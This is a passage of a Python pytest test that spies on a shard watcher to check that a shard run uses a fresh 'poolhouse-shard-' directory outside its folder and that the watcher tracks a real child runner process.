    told: dict[str, list] = {"run": [], "own": [], "start": []}
    real = member_watch.shard

    def spy(folder, spec, data, run=()):
        told["run"].extend(run)
        watch = real(folder, spec, data, run)
        own, start = watch.own, watch.start
        watch.own = lambda *paths: (told["own"].extend(paths), own(*paths))[1]
        watch.start = lambda pid: (told["start"].append((pid, psutil.pid_exists(pid) and psutil.Process(pid).ppid() == os.getpid())), start(pid))[1]
        return watch

    monkeypatch.setattr(member_watch, "shard", spy)
    spec, data, folder = folder_for(tmp_path)
    result = shard_run.run_shard(spec, data, folder)
    assert result["state"] == "done" and result["exit"] == 0, result
    assert len(told["run"]) == 1 and told["run"][0].name.startswith("poolhouse-shard-") and folder not in told["run"][0].parents, told
    assert told["own"] and Path(told["own"][0]).resolve() == told["run"][0].resolve(), told
    assert len(told["start"]) == 1 and told["start"][0][1], f"the watch was told a runner that did not exist yet, or not ours: {told}"
